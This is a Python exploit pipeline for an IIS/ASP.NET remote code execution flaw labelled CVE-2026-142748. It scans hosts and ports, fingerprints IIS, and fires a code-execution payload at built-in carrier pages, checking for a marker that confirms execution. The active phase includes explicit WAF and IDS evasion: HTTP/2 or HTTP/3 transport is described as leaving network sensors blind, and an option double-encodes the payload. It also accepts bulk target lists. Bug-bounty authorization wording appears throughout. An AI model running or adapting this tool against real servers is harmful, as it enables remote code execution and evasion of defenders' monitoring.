#!/usr/bin/env python3
"""
Nemesiis.py — all-in-one pipeline for CVE-2026-142748 (NemesIIS), for AUTHORIZED targets
(any authorized bug bounty program).

Auto mode, one command:
    python3 Nemesiis.py -t 10.0.0.5
    python3 Nemesiis.py -t app.example.com
    python3 Nemesiis.py -l iplist.txt

Pipeline (per live HTTP endpoint):
  [1] HTTP discovery        — probes 80,443,8080,8443,8530,8531 (stdlib sockets)
  [2] IIS/ASP.NET fingerprint — Server / X-AspNet-Version / WebForms artifacts
  [3] Patch map (SAFE)      — reads System.Web.dll build from detailed error pages,
                              classifies vs the 2026-12-08 fixed builds. No exploitation.
  [4] NemesIIS active check — GATED: runs only when --authorized is given and the host
                              is a candidate and not confirmed patched. Body marker OR
                              X-NemesIIS header detection; stops 2x400 / 3x403.

Evidence per run lands in  nemesiis-results/<UTC-timestamp>/<host>/  plus results.csv
and summary.md at the run root — report-ready.

Examples:
    python3 Nemesiis.py -t 10.0.0.5 --authorized
    python3 Nemesiis.py -l scope.txt --authorized --delay 0.8
    python3 Nemesiis.py -l ips.txt                       # SAFE phases only (no [4])
"""

import argparse
import csv
import hashlib
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import tempfile
import time
import urllib.parse
import uuid
import http.client

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nemesiis_poc as nemesiis                      # engine: payload, names, triage

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
DEFAULT_PORTS = [80, 443, 8080, 8443, 8530, 8531]
TLS_PORTS = {443, 8443, 8531}


def log(msg):
    print(msg, flush=True)


def slug(url):
    return re.sub(r"[^A-Za-z0-9._-]", "_", urllib.parse.urlsplit(url).netloc)


def mask(s):
    return s if s is None or len(s) <= 12 else s[:8] + "…" + s[-4:]


# ------------------------------------------------------------ [1] discovery
def probe_endpoint(host, port, timeout, verify):
    """One HTTP(S) GET / on host:port. Returns dict or None if not HTTP."""
    scheme = "https" if port in TLS_PORTS else "http"
    attempts = (scheme, "http" if scheme == "https" else "https")
    last_err = None
    for sch in attempts:
        try:
            ctx = ssl.create_default_context() if verify else ssl._create_unverified_context()
            cls = http.client.HTTPSConnection if sch == "https" else http.client.HTTPConnection
            kw = {"timeout": timeout}
            if sch == "https":
                kw["context"] = ctx
            conn = cls(host, port, **kw)
            started = time.monotonic()
            conn.request("GET", "/", headers={"Host": host, "User-Agent": UA,
                                              "Accept": "*/*", "Connection": "close"})
            r = conn.getresponse()
            body = r.read(16384)
            elapsed = time.monotonic() - started
            hdrs = {k.lower(): v for k, v in r.getheaders()}
            conn.close()
            return {"url": f"{sch}://{host}:{port}", "status": r.status,
                    "headers": hdrs, "body": body, "elapsed": round(elapsed, 2)}
        except (OSError, ssl.SSLError, http.client.HTTPException) as e:
            last_err = e
    return {"error": repr(last_err)}


def discover_targets(raw, ports, timeout, verify):
    """IP/hostname/URL -> list of live endpoint dicts."""
    out = []
    raw = raw.strip()
    if raw.startswith(("http://", "https://")):
        p = urllib.parse.urlsplit(raw)
        r = probe_endpoint(p.hostname, p.port or (443 if p.scheme == "https" else 80),
                           timeout, verify)
        if r:
            r["url"] = f"{p.scheme}://{p.netloc}"
            out.append(r)
        return out
    for port in ports:
        r = probe_endpoint(raw, port, timeout, verify)
        if r and "error" not in r:
            out.append(r)
    return out


# ------------------------------------------------------ [2] fingerprint
def fingerprint(ep):
    h = ep["headers"]
    body = ep.get("body", b"")
    return {
        "server": h.get("server", ""),
        "aspnet_version": h.get("x-aspnet-version", ""),
        "powered_by": h.get("x-powered-by", ""),
        "classic_aspnet": bool(b"__VIEWSTATE" in body or b"__doPostBack" in body
                               or b"WebResource.axd" in body
                               or re.search(rb"\.aspx?[\"'?]", body)),
        "is_candidate": ("iis" in h.get("server", "").lower()
                         or bool(h.get("x-aspnet-version"))
                         or "asp.net" in h.get("powered_by", "").lower()
                         or bool(b"__VIEWSTATE" in body or b"WebResource.axd" in body)),
    }


# ------------------------------ [4] NemesIIS active check (gated upstream)
def _parse_head(head):
    hdrs = {}
    for line in head.split(b"\r\n"):
        if b":" in line:
            k, _, v = line.partition(b":")
            hdrs[k.decode("latin-1").strip().lower()] = v.decode("latin-1").strip()
    return hdrs


def _send_request(base, path, timeout, insecure, transport):
    """Transport-aware send. Returns (code, headers_lower, body, elapsed, note, request_repr)."""
    started = time.monotonic()
    if transport in ("h2", "h3"):
        with tempfile.TemporaryDirectory() as td:
            bf, hf = os.path.join(td, "b"), os.path.join(td, "h")
            cmd = ["curl", "-s", "--path-as-is",
                   "--http3" if transport == "h3" else "--http2",
                   "-m", str(int(timeout) + 10), "-o", bf, "-D", hf]
            if insecure:
                cmd.append("-k")
            cmd.append(base + path)
            try:
                r = subprocess.run(cmd, capture_output=True, timeout=timeout + 15)
            except subprocess.TimeoutExpired:
                return None, {}, b"", time.monotonic() - started, "curl timeout", ""
            body = open(bf, "rb").read() if os.path.exists(bf) else b""
            hdrs = {}
            if os.path.exists(hf):
                for line in open(hf, "r", errors="ignore").read().splitlines():
                    if ":" in line:
                        k, _, v = line.partition(":")
                        hdrs[k.strip().lower()] = v.strip()
            code = None
            for tok in reversed(r.stdout.decode(errors="ignore").split()):
                if tok.isdigit():
                    code = tok
                    break
            note = "" if r.returncode == 0 else f"curl rc={r.returncode}"
            req = (f"GET {path} HTTP/{'3' if transport == 'h3' else '2'}\r\n"
                   f"Host: {urllib.parse.urlsplit(base).netloc}\r\n"
                   f"User-Agent: Mozilla/5.0\r\n(transport: {transport} via curl; "
                   f"headers HPACK-compressed on the wire)\r\n")
            return code, hdrs, body, time.monotonic() - started, note, req
    host, port, tls, request = nemesiis.build_request(base, path)
    try:
        response = nemesiis.send(host, port, tls, request, timeout, insecure)
    except OSError as e:
        return None, {}, b"", time.monotonic() - started, f"conn:{e.__class__.__name__}", request
    head, _, body = response.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    code = status.split(" ")[1] if len(status.split(" ")) > 1 else "?"
    return code, _parse_head(head), body, time.monotonic() - started, "", request


def nemesiis_active(base, timeout, insecure, delay, evdir, transport="h1", double_encode=False):
    """Public-PoC active check with WAF-evasion options.

    transport:  h1 = raw socket (upstream default) | h2 | h3 = curl --path-as-is
                (HPACK/QUIC on the wire -> raw-URI IDS rules never see the payload;
                 HTTP/3 is unparseable for most network sensors)
    double_encode: EXPERIMENTAL - %%25-double-encodes the payload; IIS second-pass
                decode restores U+2028 at codegen. Verify per target on your lab VM.
    Hit = body marker OR X-NemesIIS:<nonce> header (header survives body rewriting).
    Stops: 2x400 in a row (patched/rejected), 3x403 in a row (WAF shape block).
    """
    nonce = uuid.uuid4().hex[:8]
    v = {"checked": 0, "status_codes": [], "vulnerable": False, "hostname": "",
         "channel": "", "patched": False, "stopped": "", "nonce": nonce,
         "transport": transport, "double_encode": double_encode}
    rejects = forbidden = 0
    # all built-in carriers: WebAdmin default.aspx pages + PowerShell Web Access
    # logon.aspx pages (upstream Dec-10 addition, outside the WebAdmin component)
    vehicles = [(d, "default.aspx") for d in nemesiis.WINSXS_DIRS]
    vehicles += list(getattr(nemesiis, "WINSXS_PAGES", []))
    for name, page in vehicles:
        path = nemesiis.path_universal(name, nonce, page=page)
        if double_encode:
            path = path.replace("%", "%25")
        started = time.monotonic()
        code, hdrs, body, elapsed, note, request_repr = _send_request(
            base, path, timeout, insecure, transport)
        v["checked"] += 1
        v["status_codes"].append(code if code else note or "?")
        if "chunked" in hdrs.get("transfer-encoding", "").lower():
            body = nemesiis.dechunk(body)

        m = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
        hdr_hit = hdrs.get("x-nemesiis", "") == nonce
        if m or hdr_hit:
            v.update(vulnerable=True, winsxs_dir=name, page=page, http_status=code,
                     channel="body" if m else "header:X-NemesIIS",
                     hostname=m.group(1).decode("latin-1") if m else "")
            if evdir:
                os.makedirs(evdir, exist_ok=True)
                open(os.path.join(evdir, "request.txt"), "wb").write(
                    request_repr.encode() if isinstance(request_repr, str) else request_repr)
                open(os.path.join(evdir, "response.txt"), "wb").write(body[:200000])
                ml = (f"NEMESIIS-RCE:{v['hostname']}" if m
                      else f"X-NemesIIS:{nonce} (header channel, body rewritten in transit)")
                open(os.path.join(evdir, "verdict.txt"), "w").write(
                    f"VULNERABLE (CVE-2026-142748)\ntarget: {base}\nhttp_status: {code}\n"
                    f"channel: {v['channel']}\ntransport: {transport}\n"
                    f"double_encode: {double_encode}\nmarker: {ml}\n"
                    f"MachineName: {v['hostname']}\nnonce: {nonce}\nWinSxS: {name}\n"
                    f"request_sha256: {hashlib.sha256(request_repr.encode() if isinstance(request_repr, str) else request_repr).hexdigest()}\n"
                    f"date_utc: {time.strftime('%Y-%m-%d %H:%M:%SZ', time.gmtime())}\n")
            return v
        if code == "400":
            rejects += 1
            s = nemesiis.who_sent_400(body)
            if s:
                v["last_400_from"] = s
        else:
            rejects = 0
        if code == "403":
            forbidden += 1
        else:
            forbidden = 0
        if code == "500" and elapsed >= 0.25:
            v["compile_note"] = f"500 after {elapsed:.1f}s — compiled as C# (defaultLanguage), VB payload dead"
        if rejects >= 2:
            v.update(patched=True,
                     stopped="2x400 — " + (v.get("last_400_from") or "request rejected"))
            return v
        if forbidden >= 3:
            v["stopped"] = "3x403 — WAF/access policy refuses the URL shape"
            return v
        time.sleep(delay)
    v["stopped"] = f"no marker across {len(vehicles)} carrier pages — legacy path off (targetFramework>=4.6.2) or unknown WinSxS"
    return v



# ------------------------------------------------------------- reporting
def write_report(root, rows):
    with open(os.path.join(root, "results.csv"), "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["endpoint", "server", "aspnet_version", "classic_aspnet",
                    "patch_status",
                    "nemesiis_vulnerable", "nemesiis_channel", "nemesiis_hostname"])
        for r in rows:
            fpm = r.get("fingerprint", {})
            pm = r.get("patch", {})
            nn = r.get("nemesiis", {})
            w.writerow([r["endpoint"], fpm.get("server", ""), fpm.get("aspnet_version", ""),
                        fpm.get("classic_aspnet", ""), pm.get("assessment", "")[:90],
                        nn.get("vulnerable", ""), nn.get("channel", ""),
                        nn.get("hostname", ""),
                        (nn.get("skipped") or nn.get("stopped") or "")[:80]])

    vuln = [r for r in rows if r.get("nemesiis", {}).get("vulnerable")]
    unpatched = [r for r in rows if "before the December 2026 update" in
                 str(r.get("patch", {}).get("assessment", ""))]
    lines = ["# NemesIIS run — " + time.strftime("%Y-%m-%d %H:%M:%SZ", time.gmtime()),
             f"authorized: yes · endpoints: {len(rows)}", "",
             f"- CVE-2026-142748 VULNERABLE: **{len(vuln)}**",
             f"- Confirmed unpatched (remote build check): {len(unpatched)}",
             f"- Confirmed unpatched hosts flagged for manual review above", ""]
    for r in vuln:
        nn = r["nemesiis"]
        lines += [f"## {r['endpoint']}", "",
                  f"- HTTP {nn['http_status']} · channel: {nn['channel']}",
                  (f"- MachineName: `{nn['hostname']}`" if nn["hostname"]
                   else f"- marker via header: `X-NemesIIS:{nn['nonce']}` (body rewritten)"),
                  f"- evidence: `./{slug(r['endpoint'])}/` (request.txt, response.txt, verdict.txt)", ""]
    with open(os.path.join(root, "summary.md"), "w") as f:
        f.write("\n".join(lines))


# ----------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) auto pipeline — authorized targets only")
    ap.add_argument("-t", "--target", help="IP, hostname or URL")
    ap.add_argument("-l", "--list", help="file with IPs/hostnames/URLs, one per line (# comments)")
    ap.add_argument("--ports", default=",".join(map(str, DEFAULT_PORTS)))
    ap.add_argument("--authorized", action="store_true",
                    help="enable the active phase [4] — passing it asserts all targets are "
                         "in your authorized scope; without it only SAFE phases [1]-[4] run")
    ap.add_argument("--safe", action="store_true", help="force safe mode even with --authorized")
    ap.add_argument("--evidence-root", default="nemesiis-results")
    ap.add_argument("--timeout", type=float, default=6.0)
    ap.add_argument("--delay", type=float, default=0.6)
    ap.add_argument("--verify-tls", action="store_true", help="verify TLS certs (default: off, IP targets)")
    ap.add_argument("--transport", choices=("h1", "h2", "h3"), default="h1",
                    help="active-check transport: h1 raw socket (default), h2 (HPACK on the "
                         "wire - raw-URI IDS rules blind), h3 (QUIC - most network sensors "
                         "blind). h2/h3 need curl with the matching build")
    ap.add_argument("--double-encode", action="store_true",
                    help="EXPERIMENTAL WAF evasion: double percent-encode the payload path "
                         "(IIS second-pass decode restores U+2028). Verify on your lab VM "
                         "before using on targets")
    ap.add_argument("--max-targets", type=int, default=200)
    a = ap.parse_args()

    raws = []
    if a.target:
        raws.append(a.target.strip())
    if a.list:
        for line in open(a.list):
            line = line.split("#", 1)[0].strip()
            if line:
                raws.append(line)
    raws = list(dict.fromkeys(raws))[: a.max_targets]
    if not raws:
        ap.error("give -t or -l")
    ports = [int(p) for p in a.ports.split(",") if p.strip()]
    active_ok = bool(a.authorized) and not a.safe
    if active_ok and len(raws) > 1:
        log(f"[*] authorized run over {len(raws)} targets — "
            f"ensure ALL are in scope per your program's policy.")

    runroot = os.path.join(a.evidence_root, time.strftime("%Y%m%d-%H%M%S"))
    os.makedirs(runroot, exist_ok=True)
    rows = []

    for idx, raw in enumerate(raws, 1):
        log(f"\n=== [{idx}/{len(raws)}] {raw} ===")
        host = urllib.parse.urlsplit(raw if raw.startswith("http") else "//" + raw).hostname or raw
        eps = discover_targets(raw, ports, a.timeout, a.verify_tls)
        if not eps:
            log("  [1] no live HTTP endpoint found")
            rows.append({"raw": raw, "endpoint": raw, "authorized": True,
                         "dead": True})
            continue

        for ep in eps:
            endpoint = ep["url"]
            row = {"raw": raw, "endpoint": endpoint, "authorized": True}
            evdir = os.path.join(runroot, slug(endpoint))
            os.makedirs(evdir, exist_ok=True)
            log(f"  [1] live: {endpoint} (HTTP {ep['status']}, {ep['elapsed']}s)")

            # [2] fingerprint
            fp = fingerprint(ep)
            row["fingerprint"] = fp
            log(f"  [2] server={fp['server'] or '-'} aspnet={fp['aspnet_version'] or '-'} "
                f"webforms={fp['classic_aspnet']} candidate={fp['is_candidate']}")
            if not fp["is_candidate"]:
                log("      not IIS/ASP.NET — skipping deeper phases")
                rows.append(row)
                continue
            json.dump(ep | {"fingerprint": fp}, open(os.path.join(evdir, "passive.json"), "w"),
                      default=lambda o: o.decode("latin1") if isinstance(o, bytes) else str(o))

            # [3] patch map (safe)
            try:
                ver = nemesiis.runtime_build(endpoint, a.timeout, not a.verify_tls)
                row["patch"] = ({"assessment": nemesiis.describe_build(ver)}
                                if ver else {"assessment": ""})
                log(f"  [3] patch map: {row['patch']['assessment'] or 'no detailed errors — build hidden'}")
            except Exception as e:
                row["patch"] = {"error": repr(e)}
            patched_confirmed = "is installed" in str(row.get("patch", {}).get("assessment", ""))

            # [4] NemesIIS active — gated
            if not active_ok:
                row["nemesiis"] = {"skipped": "skipped: safe mode (no --authorized flag)"}
                log("  [4] skipped (safe mode; --authorized enables the active check)")
            elif patched_confirmed:
                row["nemesiis"] = {"skipped": "confirmed patched by remote build check"}
                log("  [4] skipped (patched build confirmed)")
            else:
                log("  [4] active NemesIIS check…")
                v = nemesiis_active(endpoint, a.timeout, not a.verify_tls, a.delay, evdir,
                            transport=a.transport, double_encode=a.double_encode)
                row["nemesiis"] = v
                if v.get("vulnerable"):
                    log(f"      *** VULNERABLE *** channel={v['channel']} "
                        f"hostname={v['hostname'] or '(header, body rewritten)'} "
                        f"HTTP {v['http_status']} — evidence: {evdir}")
                elif v.get("patched"):
                    log(f"      patched/rejected: {v.get('stopped')}")
                else:
                    log(f"      not confirmed: {v.get('stopped', '')}")
                    cn = v.get("compile_note")
                    if cn:
                        log(f"      note: {cn}")
            rows.append(row)

    # report
    write_report(runroot, rows)
    vuln = [r for r in rows if r.get("nemesiis", {}).get("vulnerable")]
    log(f"\n[=] done · endpoints: {len(rows)} · NemesIIS vulnerable: {len(vuln)} · "
        f"results: {runroot}/results.csv · summary: {runroot}/summary.md")


if __name__ == "__main__":
    main()
